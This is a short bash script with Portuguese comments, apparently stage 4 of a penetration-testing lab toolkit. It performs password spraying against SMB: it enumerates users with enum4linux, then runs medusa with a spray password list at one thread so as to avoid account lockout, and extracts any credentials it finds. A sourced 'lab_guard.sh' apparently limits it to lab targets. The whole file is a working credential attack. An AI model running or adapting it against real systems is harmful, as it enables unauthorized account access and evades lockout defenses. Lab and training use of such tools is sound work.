#!/usr/bin/env bash
# Etapa 4 - Password spraying no SMB: poucas senhas contra muitos usuários.
# Usa a lista de usuários gerada na enumeração (smb_users.txt).
set -e
TARGET="$1"
source "$(dirname "$0")/lab_guard.sh" "$TARGET"
WL="$(dirname "$0")/../wordlists"
USERS="${2:-$WL/smb_users.txt}"

if [[ ! -s "$USERS" ]]; then
  echo "[*] Gerando $USERS a partir do enum4linux..."
  enum4linux -U "$TARGET" | grep -oP 'user:\[\K[^\]]+' | sort -u > "$USERS"
fi
echo "[*] $(wc -l < "$USERS") usuários carregados."

mkdir -p evidencias
# -t 1 e uma senha por rodada simulam o spraying "lento" (evita bloqueio de conta)
medusa -h "$TARGET" \
       -U "$USERS" \
       -P "$WL/spray_passwords.txt" \
       -M smbnt -t 1 \
       -O evidencias/medusa_smb.log

echo "[+] Credenciais encontradas:"
grep "ACCOUNT FOUND" evidencias/medusa_smb.log || echo "    nenhuma"
